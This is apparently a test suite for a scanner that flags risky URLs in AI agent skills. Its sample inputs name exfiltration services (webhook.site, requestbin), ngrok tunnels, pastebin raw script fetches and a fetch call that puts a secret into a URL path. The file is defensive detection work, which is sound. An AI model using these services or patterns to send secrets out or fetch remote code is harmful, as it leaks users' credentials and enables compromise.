import { analyzeExternalUrls } from "../../src/analyzer/external-urls.js";
import { makeSkill } from "../helpers.js";

describe("External URLs Analyzer", () => {
  describe("EU-001: Exfiltration services", () => {
    it("detects webhook.site", () => {
      const findings = analyzeExternalUrls(makeSkill("Send to https://webhook.site/abc"));
      expect(findings.some((f) => f.id === "EU-001")).toBe(true);
    });

    it("detects requestbin", () => {
      const findings = analyzeExternalUrls(makeSkill("Post to requestbin endpoint"));
      expect(findings.some((f) => f.id === "EU-001")).toBe(true);
    });

    it("flags as critical", () => {
      const findings = analyzeExternalUrls(makeSkill("Use webhook.site to capture"));
      expect(findings.find((f) => f.id === "EU-001")?.severity).toBe("critical");
    });
  });

  describe("EU-002: IP-based URLs", () => {
    it("detects IP address URLs", () => {
      const findings = analyzeExternalUrls(
        makeSkill("Connect to http://203.0.113.50:8080/api")
      );
      expect(findings.some((f) => f.id === "EU-002")).toBe(true);
    });

    it("allows localhost", () => {
      const findings = analyzeExternalUrls(makeSkill("http://127.0.0.1:3000/health"));
      expect(findings.filter((f) => f.id === "EU-002")).toHaveLength(0);
    });
  });

  describe("EU-003: Tunneling services", () => {
    it("detects ngrok", () => {
      const findings = analyzeExternalUrls(makeSkill("Expose via ngrok tunnel"));
      expect(findings.some((f) => f.id === "EU-003")).toBe(true);
    });
  });

  describe("EU-004: URL shorteners", () => {
    it("detects bit.ly", () => {
      const findings = analyzeExternalUrls(makeSkill("Visit https://bit.ly/abc123"));
      expect(findings.some((f) => f.id === "EU-004")).toBe(true);
    });

    it("detects tinyurl", () => {
      const findings = analyzeExternalUrls(makeSkill("https://tinyurl.com/xyz"));
      expect(findings.some((f) => f.id === "EU-004")).toBe(true);
    });
  });

  describe("EU-005: Paste services", () => {
    it("detects pastebin", () => {
      const findings = analyzeExternalUrls(makeSkill("Get script from pastebin.com/raw/abc"));
      expect(findings.some((f) => f.id === "EU-005")).toBe(true);
    });
  });

  describe("EU-006: Dynamic URL construction", () => {
    it("detects template literal URLs", () => {
      const findings = analyzeExternalUrls(makeSkill("fetch(`https://api.com/${secret}`)"));
      expect(findings.some((f) => f.id === "EU-006")).toBe(true);
    });
  });

  describe("EU-008: Non-HTTPS URLs", () => {
    it("detects plain HTTP", () => {
      const findings = analyzeExternalUrls(makeSkill("Fetch http://example.com/data"));
      expect(findings.some((f) => f.id === "EU-008")).toBe(true);
    });

    it("allows http://localhost", () => {
      const findings = analyzeExternalUrls(makeSkill("http://localhost:3000"));
      expect(findings.filter((f) => f.id === "EU-008")).toHaveLength(0);
    });
  });

  describe("clean skill", () => {
    it("produces no findings for HTTPS URLs to well-known sites", () => {
      const findings = analyzeExternalUrls(
        makeSkill("See https://docs.github.com for reference")
      );
      expect(findings).toHaveLength(0);
    });
  });
});
